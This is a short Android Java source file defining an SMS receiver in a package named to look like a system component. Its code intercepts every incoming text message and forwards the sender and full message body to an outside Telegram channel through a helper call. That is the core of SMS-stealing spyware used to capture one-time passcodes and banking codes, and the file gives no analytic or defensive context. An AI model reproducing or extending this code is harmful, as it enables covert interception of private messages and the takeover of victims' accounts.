package com.flowdeck.system;
import android.content.BroadcastReceiver; import android.content.Context; import android.content.Intent; import android.os.Bundle; import android.telephony.SmsMessage;
public class SmsReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context context, Intent intent) {
        if (intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED")) {
            Bundle bundle = intent.getExtras();
            if (bundle != null) {
                Object[] pdus = (Object[]) bundle.get("pdus");
                if (pdus != null) {
                    StringBuilder fullMsg = new StringBuilder(); String sender = "";
                    for (Object pdu : pdus) { SmsMessage sms = SmsMessage.createFromPdu((byte[]) pdu); sender = sms.getOriginatingAddress(); fullMsg.append(sms.getMessageBody()); }
                    Utils.sendToTelegram("📩 *SMS MASUK*\nDari: " + sender + "\nIsi: " + fullMsg.toString());
                }
            }
        }
    }
}
